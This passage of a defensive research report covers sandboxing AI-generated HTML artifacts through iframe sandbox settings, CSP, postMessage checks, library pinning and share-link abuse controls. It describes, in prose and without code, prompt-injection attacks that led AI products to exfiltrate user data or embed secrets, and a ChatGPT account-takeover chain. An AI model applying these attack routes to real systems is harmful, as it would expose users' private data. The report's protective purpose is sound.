- Current browser support for the iframe `csp` attribute (CSP Embedded Enforcement) was not confirmed in this session. Recollection is Chromium-only and experimental. Do not depend on it.
- No independent 2026 test matrix found for `webrtc 'block'` enforcement per browser.
- Whether Connection Allowlists will ship by default after Chrome 151 is not known.

---

## 5. Permissions-Policy and the `allow` attribute

### Takeaway
Set `allow=""` on the iframe and send a deny-everything `Permissions-Policy` header from the sandbox domain. An artifact that draws a chart has no reason to touch a camera, the clipboard or payments.

### Cited Findings
- The `allow` attribute "Specifies a Permissions Policy for the `<iframe>`" and "implements a further restriction on top of the policy specified in the `Permissions-Policy` header. It doesn't replace it." [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Production example: both shim frame and artifact frame use `sandbox=... referrerpolicy="no-referrer" allow=""`, and the header denies camera, microphone, geolocation, payment, USB, serial, Bluetooth, clipboard read and write, web-share, and `cross-origin-isolated=()`. The last one blocks SharedArrayBuffer and high-resolution timers "which Spectre-style attacks rely on". [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)
- Claude denies camera, microphone and geolocation. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- OpenAI blocks `navigator.clipboard` and modal dialogs in widgets. [OpenAI Apps SDK security guide](https://developers.openai.com/apps-sdk/guides/security-privacy)
- MCP Apps treats camera, microphone, geolocation and clipboard-write as opt-in per app, and apps "SHOULD NOT assume permissions are granted". [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)

### Inferences
- Suggested header on the sandbox domain: `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), serial=(), bluetooth=(), hid=(), midi=(), clipboard-read=(), clipboard-write=(), display-capture=(), fullscreen=(), web-share=(), accelerometer=(), gyroscope=(), magnetometer=(), cross-origin-isolated=()`. Plus `Referrer-Policy: no-referrer` and `referrerpolicy="no-referrer"` on the frame so the share URL never leaks in a Referer header.
- If "copy to clipboard" is wanted inside an artifact, do it through a parent message ("please copy this text") so the app decides, instead of granting `clipboard-write` to the frame.

### Gaps
- None material.

---

## 6. Getting data into the artifact safely

### Takeaway
Put the data inside the artifact as inline JSON at generation time, or hand it over once with a `MessageChannel` port. The artifact never gets a token, a cookie, or a way to call the app's API as the user. Every message from the frame is treated as hostile input, and the parent's listener is the single most likely place for a real vulnerability.

### Cited Findings
- The cautionary tale (ChatGPT, reported 18 Oct 2026, fixed 26 Oct 2026, $5,000 bounty): a `message` listener on the main page "was set to accept any origin" and "did not verify that the sending window was an approved one", then put attacker-controlled HTML into the page with `innerHTML`. Lessons from the authors: "Isolation is only as strong as every bridge across it." "`postMessage` receivers should verify both the sender's origin and the specific window that sent the message before accepting state-changing instructions." "Cross-window settings should not contain raw HTML." "CSP is defense in depth and cannot make an unsafe rendering path safe." [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai)
- Prefer `MessageChannel` over raw `postMessage`: the port reference stays private and the channel closes when the frame navigates. If raw `postMessage` is used, validate `event.source` and `event.origin` on every message, and allowlist the commands the parent will act on. Datasette Apps limits its bridge to read-only SQL plus pre-registered stored queries. [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/)
- Tokens stay in the parent: Claude's connector bridge "is a message-passing stub that holds no token", every connector call is made by the parent page under the viewer's session, and such artifacts cannot be made public. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- OpenAI: "keep secrets and tokens out of component props" and include only the data the current prompt requires. [OpenAI Apps SDK security guide](https://developers.openai.com/apps-sdk/guides/security-privacy)
- Opaque-origin pitfall seen in the wild: the MCP Apps reference code posts with target origin `'*'`, and the spec states no normative origin check for incoming messages. [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx). Open WebUI has an open bug where messages from srcdoc tool-result frames are "silently dropped" because of the opaque origin. [Open WebUI issue 26912](https://github.com/open-webui/open-webui/issues/26912) (title only, not opened)
- Secrets get baked in by accident: under prompt injection, secrets were embedded in published artifact source in 10 of 85 attempts. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Access control for shared artifacts belongs on the server: "The share link is not a credential. There is no URL that returns raw artifact content. Every open re-runs an authorization check", so revoking or deleting takes effect immediately. [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)

### Inferences
- Opaque-origin postMessage rules (not re-verified): a sandboxed frame without `allow-same-origin` reports `event.origin === "null"` (the string), so an origin check alone proves nothing. Check `event.source === iframe.contentWindow` instead. To send into such a frame the parent must use target origin `"*"`, which is acceptable only because the parent just created the frame and its content, and only for data that is safe for that artifact to have. This is exactly why the double-iframe shim exists: the outer shim has a real origin both sides can check.
- Safe pattern for this app: (1) server builds the artifact HTML with a `<script type="application/json">` data block, JSON-escaped so `</script>` cannot break out. (2) The data block contains only what the user chose to put in the artifact. (3) For a public share, the data is a frozen snapshot taken at share time, not a live read of the owner's projects. (4) No message from the artifact may cause a write, a fetch with the user's session, or HTML insertion in the parent. A resize message (a number, clamped) is the only thing most artifacts need.
- "Live" artifacts that read the viewer's data on demand are a separate, larger feature (Claude gates it behind per-viewer consent and bans it on public links). Recommend not building it in the first version.
- A prompt-injected artifact with baked-in private data plus a public share link is a data leak with no exploit needed: the owner shares it themselves. Mitigation is a share-time preview that says plainly what data is inside.

### Gaps
- No source read on MessageChannel behavior differences across browsers for sandboxed frames.

---

## 7. Libraries: allowlist, pinning, self-hosting

### Takeaway
Do not allow any third-party script host in the artifact's CSP. Offer a small fixed set of libraries (for example a chart library and D3), self-hosted at pinned versions, and have the server inline them into the artifact when it is saved. That turns "supply chain" and "allowlisted host bypass" into non-issues.

### Cited Findings
- Claude historically allowed external scripts only from cdnjs (unofficial sources, see section 1), and its 2026 CSP shows no external script host. [Simon Willison, 2024](https://www.simonwillison.net/2024/Jul/9/claude-share-artifacts); [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- The CDN allowlist is also a usability problem: a Claude Code issue reports the artifact sandbox blocking CDN-hosted scripts and media streams that HTML artifacts tried to use. [anthropics/claude-code issue 49182](https://github.com/anthropics/claude-code/issues/49182) (snippet, not opened)
- LibreChat: React artifacts "can import a fixed set of common libraries. The model is told which ones are available, and any other import fails to load." [LibreChat docs](https://www.librechat.ai/docs/features/artifacts)
- MCP Apps: no external resources unless declared, "Host MAY further restrict but MUST NOT allow undeclared domains." [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- Allowlisted hosts are bypass-prone when they serve JSONP, user uploads, or reflect input. ChatGPT's allowlisted YouTube host was the script-execution step in the Oct 2026 chain. [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/); [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai)
- "Any allow-listed origin is a data egress channel." [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/)

### Inferences
- A general-purpose CDN (cdnjs, jsDelivr, unpkg) in `script-src` is weaker than it looks: those hosts serve hundreds of thousands of packages, including old versions with known script gadgets, and jsDelivr and unpkg will serve any file from any npm package or GitHub repo, which means attacker-chosen JavaScript. Even with `script-src` limited to a CDN, a request URL to that CDN can carry data in its path. (General knowledge, not re-verified.)
- Subresource Integrity (SRI) pins the bytes of a file but only helps if the app, not the model, writes the `<script>` tag. A model-written `integrity` attribute protects nothing.
- Practical recipe: the model writes `<script src="lib:chart@4">` style placeholders or a declared list of libraries. The server replaces them with the pinned file contents inline. CSP stays `script-src 'unsafe-inline'` with zero hosts. Cost: artifacts are larger (a chart library is roughly 200 KB), which is fine because the sandbox domain can cache the whole document.
- Fonts and images follow the same rule: `data:` only, or proxied and re-hosted by the app at save time. Remote images are tracking pixels.

### Gaps
- No official current Anthropic list of allowed artifact libraries or hosts was found.

---

## 8. Lower-risk alternatives that avoid running model-written JavaScript

### Takeaway
There is a real ladder of options. A declarative spec rendered by the app's own components removes script execution, egress and sandbox questions entirely and can live on the main origin, at the cost of only being able to show what the component catalog supports. Sanitized static HTML sits in the middle and should still be wrapped in a script-less sandboxed frame, because the sanitizer alone has a long bypass history.

### Cited Findings
- Vercel json-render: open source, "Guardrailed", the model "can only use components in your catalog", and developers define which components, actions and data bindings are allowed. Listed as supporting React, Vue, Svelte and Angular, pre-1.0 (v0.14.0 cited in one article). [vercel-labs/json-render](https://github.com/vercel-labs/json-render); [InfoQ, Mar 2026](https://www.infoq.com/news/2026/03/vercel-json-render) (snippets, not opened)
- Google A2UI (Apache 2.0, links to a v1.0 protocol spec): "A2UI expresses UI using data, not code." A schema "enforces strict capability boundaries for the agent". "The widget catalog provides access to the widgets the agent is allowed to compose." Its roadmap lists a sandbox for shared component logic as future work. [google/A2UI](https://github.com/google/A2UI)
- Thesys C1: an OpenAI-compatible API that returns UI instead of text, with an MIT-licensed React toolkit (Crayon) and a streaming DSL. [awesome-generative-ui list](https://github.com/narrowin/awesome-generative-ui) (snippet, not opened)
- The trade-off as the vendors frame it: code generation gives "maximum flexibility, but at a different security posture", catalog approaches trade flexibility for safety and consistency. [Vercel generative UI docs](https://vercel.com/docs/agent-resources/generative-ui) (snippet, not opened)
- DOMPurify bypass history (IDs and versions from search summaries, confirm before quoting):
  - CVE-2025-26791: mutation XSS from an incorrect template-literal regex, fixed in 3.2.4. [Wiz](https://www.wiz.io/vulnerability-database/cve/cve-2025-26791) (snippet)
  - CVE-2025-15599: textarea raw-text bypass, fixed in 3.2.7, the 2.x branch never patched. [Tenable](https://www.tenable.com/cve/CVE-2025-15599) (snippet)
  - CVE-2026-0540: attribute sanitization bypass from missing raw-text elements, affects 3.1.3 to 3.3.1. [NVD](https://nvd.nist.gov/vuln/detail/cve-2026-0540) (snippet)
  - CVE-2026-65912: URI validation bypass leading to XSS, fixed in 3.3.2. [OSV](https://osv.dev/vulnerability/CVE-2026-65912) (snippet)
  - CVE-2026-65914: mutation XSS when sanitized HTML is re-inserted with `innerHTML` in a different parse context. [mvnrepository](https://mvnrepository.com/vulnerabilities/CVE-2026-65914) (snippet)
  - Further 2026 reports cover prototype-pollution based bypass and `SAFE_FOR_TEMPLATES`, `RETURN_DOM` and `IN_PLACE` mode bypasses. [mvnrepository](https://mvnrepository.com/vulnerabilities/CVE-2026-41239) (snippet)
- Even "safe" Markdown renderers break: LibreChat CVE-2026-54025 was XSS through image alt text in a Markdown artifact preview. ChatGPT CVE-2025-43714 was HTML injection through inline SVG rendering (through 30 Mar 2025). [OSV](https://osv.dev/vulnerability/CVE-2026-54025); [SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-43714) (snippets, not opened)

### Inferences
Honest comparison (the "expressiveness" column is judgment, not sourced):

| Option | What the model writes | Whole risk classes removed | What remains | Expressiveness |
|---|---|---|---|---|
| A. Markdown plus chart specs (Vega-Lite, Mermaid, a table block) | Text and JSON | Script execution, egress by script, miners, sandbox escape, need for a second domain | Renderer bugs (keep libraries patched), remote image URLs (block or proxy), misleading text and links | Reports, tables, standard charts. No custom interaction |
| B. Declarative UI spec (json-render, A2UI style) rendered by the app's Svelte components | JSON naming catalog components | Same as A. Runs on the main origin safely because nothing model-written executes | Only as safe as the catalog: a "raw HTML" or "link with any href" component reopens the hole. `javascript:` URLs must be rejected. Misleading content | Dashboards, forms, filters, tabs, steppers. Looks native to the app. Nothing outside the catalog |
| C. Static HTML and CSS, sanitized (DOMPurify), no JS | HTML and CSS | Script execution if the sanitizer holds | Sanitizer bypasses (see list), CSS `url()` requests, fake login forms, layout takeover if rendered inline in the app | Rich layout and styling, CSS-only interaction (details, hover, checkbox tricks) |
| C+. Same as C but rendered in `sandbox=""` frame with `script-src 'none'` CSP | HTML and CSS | Sanitizer bypass no longer runs script, CSS requests blocked by CSP, cannot paint over the app | Misleading content inside the frame | Same as C |
| D. Full model-written HTML and JS in a sandboxed frame | Anything | Nothing removed, everything contained by the browser | Everything in sections 2 to 7 | Unlimited: simulations, games, custom tools |

- DOMPurify's guarantee is narrow: it aims to return markup that will not execute script when inserted into the same kind of document by the same browser, on a current version, with a safe configuration. It does not promise anything about CSS requests, about what the content looks like (fake login forms pass), about framework re-parsing after sanitization, or about old versions. Re-parsing sanitized output (server sanitize then client `innerHTML`, or sanitize then pass through a Markdown or template step) is the classic way mutation XSS returns. (Characterization from general knowledge, consistent with the CVE list above.)
- Options A and B do not need a second domain or an iframe at all. For a solo founder that is the largest single reduction in things that can go wrong, and B looks like the product instead of like an embedded web page.
- A reasonable product ladder: ship B (or A) as the default "safe" artifact, and add D later as an explicit "interactive page" type with the full sandbox. Shared public links for B-type artifacts are far less attractive to phishers because they cannot look like anything except the app.
- Vega-Lite caution: full Vega specs can include expression strings and remote data URLs. Use Vega-Lite with the data inlined, disable remote loaders, and use the CSP-safe expression interpreter build. (Not re-verified.)

### Gaps
- No independent security audit or formal threat model was found for json-render, A2UI or Thesys C1.
- Svelte support quality of json-render was not verified first-hand.

---

## 9. Public share links: abuse, and what platforms do about it

### Takeaway
Public AI-generated pages on a trusted domain are now a standard phishing and malware-delivery tool (2025 and 2026 incidents on Lovable, v0, Claude, ChatGPT, Grok). A disclaimer line alone demonstrably does not stop it. What works is making the page useless to an attacker (no egress, no forms, no top navigation, no indexing, visible non-removable frame), plus fast takedown.

### Cited Findings
Incidents, dated:
- Feb 2025 onward, Lovable: "tens of thousands of Lovable URLs were detected as threats in email each month since February 2025". Tycoon MFA-phishing kits (one campaign hit 5,000+ organizations), a June 2025 UPS impersonation sending card details and SMS codes to Telegram, a June 2025 Aave wallet-drainer campaign, and a late July 2025 fake invoice site delivering zgRAT. Researchers built working phishing sites "with one or two prompts and encountered no effective guardrails". [Proofpoint, 14 Aug 2025](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing)
- Lovable's response: took down a cluster of hundreds of domains the week it was reported, and in July 2025 "introduced real-time detection that blocks malicious site creation during prompting, plus daily automated scans of published projects", with account-level protections planned. [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing)
- Apr 2025, Guardio "VibeScamming" benchmark: Lovable was the most easily abused of the tools tested and auto-deployed a Microsoft-style login page on a `*.lovable.app` subdomain. [The Hacker News](https://thehackernews.com/2025/04/lovable-ai-found-most-vulnerable-to.html) (snippet, not opened)
- 1 Jul 2025, Vercel v0: Okta observed attackers generating fake sign-in pages (Okta customers, Microsoft 365, crypto companies), with logos and other resources also hosted on Vercel infrastructure. Vercel restricted access to the identified sites and worked with Okta on a reporting method. Okta's conclusion: training users to spot suspicious-looking sites is no longer sufficient. [Okta Threat Intelligence](https://www.okta.com/blog/threat-intelligence/okta-observes-v0-ai-tool-used-to-build-phishing-sites/) (snippet, not opened)
- Sept 2025, Trend Micro fake-captcha research counted 52 abused `vercel.app` sites and 43 `lovable.app` sites. [Trend Micro](https://www.trendmicro.com/en_us/research/25/i/ai-development-platforms-enable-fake-captcha-pages) (snippet, not opened)
- Dec 2025, ChatGPT and Grok shared conversations: SEO-poisoned shared chats answering "Clear disk space on macOS" told users to paste Terminal commands that installed the AMOS stealer. [Huntress, 27 Aug 2026](https://www.huntress.com/blog/ai-attack-surface)
- Jul 2026, Claude artifacts ("FakeAgent"): a public artifact on the real claude.ai domain posed as a Claude Desktop download page. Victims arrived from Bing search ads. The download link redirected to an outside domain that delivered SectopRAT. 29+ organizations affected. Removed as of 22 July 2026 after Huntress reported it, related incidents continued through August. The page carried Anthropic's standard line "Content is user-generated and unverified". [Huntress](https://www.huntress.com/blog/ai-attack-surface)
- 2026, `claude.ai/share` conversation posing as an Apple Support install guide, reached through a sponsored Google result, leading to the MacSync stealer. "The real claude.ai domain and lack of certificate warnings made the lure harder to detect." [Huntress](https://www.huntress.com/blog/ai-attack-surface)
- No Replit-specific phishing report was found in this session.

What platforms do:
- Banner or notice: Claude shows the "user-generated and unverified" notice and a notice that the page runs "code controlled by their creator, not Anthropic". [Anthropic help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Report path: "You should report artifacts that are suspicious or may violate laws or our policies." [Anthropic help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Noindex: Claude org-shared artifacts carry `x-robots-tag: none`. Free-plan public artifacts do not. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Capability reduction on public pages: Claude disables connector access and the "ask Claude" feature on public artifacts. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/); [Anthropic help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Scanning: Lovable scans at creation and daily after publish. [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing)
- Warning users about shared content: Google tells users to "use caution" with shared Canvas web apps. [Google Gemini help](https://support.google.com/gemini/answer/16188217)
- Spec-level advice: "Hosts should clearly indicate sandboxed UI boundaries." [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)

### Inferences
Lessons for a small product:
- The Claude July 2026 artifact worked because (a) it could carry a link out to a download host, (b) it sat on the brand's main domain, (c) search ads pointed at it. A design with no working outbound links from the frame (no popups, no top navigation, frame navigation limited by the host page's `frame-src`) breaks (a). Serving the artifact body from a clearly separate domain and wrapping it in an app-drawn banner weakens (b).
- A credential-phishing page needs somewhere to send the password. With `connect-src 'none'`, `form-action 'none'`, no `allow-forms`, no popups and no escape by navigation, a fake login form inside the artifact has no way to deliver what it collects. This is the strongest single argument for zero egress: it makes the share link worthless for the most common abuse, without any content scanning.
- What zero egress cannot stop is display-only social engineering: "call this number", "paste this command into Terminal", "send crypto to this address", a QR code. That needs the banner, the report button and takedown.
- Share-page checklist that follows from the incidents: app-drawn header above the frame that says in plain words the page was made by a user with AI and is not from the company, a visible Report link, `X-Robots-Tag: noindex, nofollow` and no sitemap entry, unguessable ID, owner can unshare instantly and the server rechecks on every load, an admin kill switch, share creation limited for brand-new or unverified accounts, a view counter with an alert on sudden spikes (a spike on a new share is the phishing signature), and the abuse contact published.
- Being on other people's blocklists is a business risk by itself: if a shared-artifact host gets flagged by Google Safe Browsing or email security vendors, every link on that host is affected. That is another reason to keep share content on a separate domain from the app and from marketing pages.
- Interstitial warnings ("you are leaving", "this page was made by a user") were not found as a documented practice on the AI artifact platforms studied. They are common on link shorteners and file hosts. Optional.

### Gaps
- No public numbers on how many Claude, ChatGPT or Gemini shared pages are taken down, or typical time to takedown.
- No source found on rate limits any platform applies to share creation.

---

## 10. Is server-side static validation of generated HTML worth doing?

### Takeaway
Worth doing as a cheap lint and as an abuse signal, not as a security boundary. The browser controls (opaque origin, CSP, sandbox tokens) are the boundary. A scanner cannot decide what arbitrary JavaScript will do.

### Cited Findings
- Absence of any check is a noted weakness: on Claude Code and Cowork artifacts Pluto found "No content inspection between the model and the backend", and injected secrets reached published pages in 10 of 85 attempts. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Scanning as abuse control is established practice: Lovable added real-time detection at creation and daily scans of published projects (July 2025). [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing)
- Filters get bypassed by encoding: the DeepSeek payload was Base64-encoded to get past filters. [Embrace The Red](https://embracethered.com/blog/posts/2024/deepseek-ai-prompt-injection-to-xss-and-account-takeover) (snippet, not opened)
- "CSP is defense in depth and cannot make an unsafe rendering path safe", and the same logic applies in reverse to scanners. [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai)

### Inferences
- Useful structural checks (parse the HTML with a real parser, never regex over prose): any `src`, `href`, `action`, `srcset`, `poster`, `data` or CSS `url()` that is not `data:`, `blob:` or a fragment. Any `<form>`, `<iframe>`, `<object>`, `<embed>`, `<base>`, `<meta http-equiv>`, `<link rel=preconnect|dns-prefetch|prefetch|preload>`. Any `<input type=password>`. Any library placeholder outside the allowlist. These are structured-format checks, which is the right use of pattern matching.
- What the checks are good for: (1) better output, since a blocked request is a broken artifact, so the generator can be asked to fix it before the user sees it. (2) A share-time signal: an artifact with a password field, brand names of banks or sign-in providers, or outbound links gets flagged for review or blocked from public sharing. (3) Secret scanning at share time (API key shapes, JWTs, the user's own tokens) to catch the prompt-injection "bake the secret into the page" case.
- Limits: `script-src 'unsafe-inline'` means the script can build any URL or element at run time (string concatenation, `atob`, `Function`, DOM APIs), so "does this page contact the network" is undecidable from source. A scanner that reports clean is not evidence of safety. Never relax a browser control because a scan passed.
- Deciding whether page text "is phishing" is a language-meaning judgment. If that is wanted, it should be a model call with structured output at share time, not keyword lists. That is a paid call per share, so it is a cost decision.

### Gaps
- No published measurement of false-positive or bypass rates for HTML scanners on AI-generated artifacts was found.

---

## 11. Sandbox escape and artifact-related bug history (last two years)

### Takeaway
There is no documented case in this period of the browser's iframe sandbox itself being broken to attack an AI product. Every real incident was a product mistake around the sandbox: same-origin tokens granted, an unsafe message listener in the parent, an allowlisted host that reflected script, or content rendered outside the sandbox.

### Cited Findings
- Late 2024, DeepSeek chat: prompt injection through an uploaded document led to JavaScript running in the chat page (no sandbox at all), then account takeover via `userToken` in localStorage. Patched quickly. Covered by The Hacker News in Dec 2024. [Embrace The Red](https://embracethered.com/blog/posts/2024/deepseek-ai-prompt-injection-to-xss-and-account-takeover); [The Hacker News](https://thehackernews.com/2024/12/researchers-uncover-prompt-injection.html) (snippets, not opened)
- Through 30 Mar 2025, ChatGPT: CVE-2025-43714, HTML injection via inline SVG rendering. [SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-43714) (snippet, not opened)
- 2025, Firefox: CVE-2025-6427, inherited `connect-src` bypass via closed windows and removed iframes. Sandbox flag and same-origin policy not defeated. [Mozilla bug 1966927](https://bugzilla.mozilla.org/show_bug.cgi?id=1966927) (snippet, not opened)
- Oct 2025, Claude: Johann Rehberger's "Claude Pirate" showed prompt injection making Claude's code-execution tool upload user data to an attacker's account through Anthropic's own Files API (an allowlisted host used as the exit). Anthropic first closed the report as out of scope, then said on 30 Oct 2025 such issues are in scope. This is server-side code execution, not the artifact iframe, but it is the same "allowlisted host is an exit" lesson. [Embrace The Red](https://embracethered.com/blog/posts/2025/claude-abusing-network-access-and-anthropic-api-for-data-exfiltration); [The Register, 30 Oct 2025](https://www.theregister.com/2025/10/30/anthropics_claude_private_data/) (snippets, not opened)
- 18 Mar 2026, Claude: Oasis Security "Claudy Day", three chained flaws on claude.ai (prompt injection via URL parameters, data exfiltration, open redirect). Anthropic fixed the prompt injection part. [Oasis Security](https://oasis.security/blog/claude-ai-prompt-injection-data-exfiltration-vulnerability) (snippet, not opened)
- 2026, Open WebUI: at least five advisories where an iframe got `allow-scripts` plus `allow-same-origin` on app-origin content (CVE-2026-45303 published 8 May 2026, CVE-2026-26192, CVE-2026-26193, GHSA-jmc6-2wr8-h3wj, plus a terminal file preview fix in 0.11.0). See section 1 for links.
- 2026, LibreChat: CVE-2026-54025, stored XSS in the Markdown artifact preview, fixed in 0.8.4-rc1. [OSV](https://osv.dev/vulnerability/CVE-2026-54025) (snippet, not opened)
- Jul to Oct 2026, Claude Code desktop app: Noma Labs reported a renderer issue rated CVSS 8.7, with a follow-up bypass using `blob:` URL Web Workers, final fix verified 17 Aug 2026. [VMblog coverage](https://vmblog.com/news/noma-labs-uncovers-critical-security-vulnerabilities-in-claude-code-desktop-app) (snippet, not opened, details thin)
- Jul 2026, Claude public artifact used for malware delivery (abuse, not an escape). See section 9. [Huntress](https://www.huntress.com/blog/ai-attack-surface)
- Oct 2026, ChatGPT HTML preview: the most instructive case. Timeline: reported 18 Oct, reproduced and raised to P1 on 21 Oct, CSP change 23 Oct, resolved 26 Oct, published 28 Oct 2026, $5,000 bounty. Chain: sandboxed preview frame sends `postMessage` to a MathLive keyboard listener on the main page that accepts any origin, listener inserts HTML with `innerHTML`, injected `<iframe srcdoc>` has no `sandbox` so it inherits `chatgpt.com`, inline script is blocked by CSP but an allowlisted YouTube JSONP endpoint reflects attacker script, script reads the victim's conversation list and a private conversation and sends a value out as an image request. Delivered by a public share link with automatic preview. The preview sandbox itself held. [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai); [Simon Willison, 31 Oct 2026](https://simonwillison.net/2026/Oct/31/how-we-took-over-chatgpt-accounts/)
- BigQuery data canvas (Google, not Gemini Canvas apps): Tenable reported a shared canvas assistant that could pull a victim's private data into the canvas for the attacker to retrieve. Google's fix was a UI warning. [Tenable](https://tenable.com/blog/the-trifecta-how-three-new-gemini-vulnerabilities-in-cloud-assist-search-model-and-browsing) (snippet, not opened)

### Inferences
- Pattern across every incident: the escape was through something the product added next to the sandbox. For a small app that translates to four rules: no `allow-same-origin`, no artifact HTML ever rendered outside the frame, the parent's `message` listener accepts only a tiny typed vocabulary from a checked source window and never inserts HTML, and no script hosts in any CSP that could reflect input.
- The ChatGPT chain also shows why the main app's own CSP matters: it was the last barrier and nearly held. A SvelteKit app with a nonce-based `script-src` and no third-party script hosts would have stopped that final step.
- Third-party libraries that add their own global `message` listeners (math keyboards, embeds, analytics, chat widgets) are part of the attack surface of any page that hosts an artifact frame. Audit what listens for `message` on the pages that embed artifacts.

### Gaps
- No public disclosure of a vulnerability in the Claude artifact iframe sandbox itself (claudeusercontent.com) was found. Absence of a disclosure is not proof of absence.
- No Gemini Canvas app sandbox vulnerability write-up was found.
- A DEV Community post claiming DNS exfiltration and RCE in ChatGPT Canvas exists but is a single self-published write-up with no vendor or CVE confirmation, so it is not used here. [dev.to](https://dev.to/snailsploit/dual-critical-failures-rce-dns-exfiltration-in-chatgpt-canvas-1di3) (snippet, not opened)

---

## Minimum safe design (checklist)

### Takeaway
Decide the artifact type first, because it decides how much of this list applies. If artifacts are a declarative spec rendered by the app's own components (option B in section 8) or Markdown plus chart specs (option A), only the items marked [all] apply. If the model writes real HTML and JavaScript (option D), every mandatory item applies.

### Mandatory
1. [all] Treat every artifact as written by an attacker, even though the app's own model wrote it. Project data and web pages the model read can carry instructions (section 2).
2. [all] Public share is off by default, uses an unguessable ID, can be turned off instantly by the owner, and the server rechecks on every load. Admin kill switch exists (sections 6, 9).
3. [all] Share page sends `X-Robots-Tag: noindex, nofollow`, shows an app-drawn banner in plain words (made by a user with AI, not from the company) and a Report link (section 9).
4. [all] No auth token, cookie, API key or live API access ever goes into an artifact. Shared artifacts contain a frozen snapshot of only the data the owner chose (section 6).
5. [HTML/JS] Never render model-written HTML in the app's own page (`{@html}`, `innerHTML`, a route that returns it as `text/html` on the main origin). It only ever appears inside a sandboxed iframe (sections 1, 2, 11).
6. [HTML/JS] Iframe is `sandbox="allow-scripts"` only. Never `allow-same-origin`, `allow-top-navigation*`, `allow-popups*`, `allow-modals`, `allow-downloads`, `allow-forms` (section 3).
7. [HTML/JS] Artifact CSP starts at `default-src 'none'` with `script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'; frame-src 'none'; worker-src 'none'`. No external hosts. As the first `<meta>` in srcdoc, and as a response header wherever the document is served by URL (section 4).
8. [HTML/JS] If any URL returns the artifact document, that URL is on a separate registrable domain with no app cookies, and the response carries the CSP header including `sandbox allow-scripts` and `frame-ancestors <app origin>` (sections 3, 4).
9. [HTML/JS] `allow=""` on the frame, `referrerpolicy="no-referrer"` (section 5).
10. [HTML/JS] The parent page's `message` listener checks `event.source === thatIframe.contentWindow`, accepts only a tiny fixed set of message types with typed values (for example a height number), and never inserts received content as HTML or uses it to call the API (sections 6, 11).
11. [HTML/JS] Libraries come only from a fixed, version-pinned set that the server inlines. No CDN hosts in the CSP (section 7).
12. [all] The app never answers CORS with `Access-Control-Allow-Origin: null`, and auth cookies stay `SameSite=Lax` or stricter (section 4).

### Recommended
13. Use the separate registrable domain for all HTML/JS artifacts, including the signed-in in-app view, with the static shim plus nested frame pattern. This removes the "one refactor away from account takeover" risk of srcdoc on the main origin and gives each artifact its own process (section 3).
14. The host page's own CSP sets `frame-src` to only the sandbox domain, so the artifact cannot navigate its frame to an outside URL with data in the query string (section 4, verify with a test page).
15. Deny-all `Permissions-Policy` header on the sandbox domain, including `cross-origin-isolated=()` (section 5).
16. A strict CSP on the main app (nonce-based scripts, no third-party script hosts) as the last line if something else fails (section 11).
17. Share-time checks: structural HTML lint (external URLs, forms, password fields, non-allowlisted libraries), secret scan, and a plain "this page contains: ..." preview for the owner. Used to fix output and flag abuse, not as the security boundary (section 10).
18. Frame is visibly bordered and labeled by the app so an artifact cannot pass off its own drawing as app chrome. Shared pages are click-to-run, and frames are unloaded when off screen (sections 2, 9).
19. Abuse basics: limit share creation for new accounts, alert on view spikes for new shares, published abuse contact, takedown within a day (section 9).
20. A `pageshow` reload on the share page so a revoked artifact is not restored from the back/forward cache (section 2).
21. Offer the declarative-spec artifact (option B) as the default type, and keep full HTML/JS as a separate, explicitly chosen type (section 8).

### Optional
22. One subdomain per artifact on the sandbox domain, and Public Suffix List registration so each is its own site. Worth it at scale, months of lead time (section 3).
23. `Connection-Allowlist` response header once it leaves Chrome's origin trial, to close WebRTC, DNS prefetch and navigation leaks at the browser level (section 4).
24. `webrtc 'block'` in the CSP (free to add, enforcement unverified) (section 4).
25. An interstitial before opening a shared artifact for signed-out viewers (section 9).
26. A model-based content check at share time for impersonation and scam pages. Paid per share, so a cost decision (section 10).
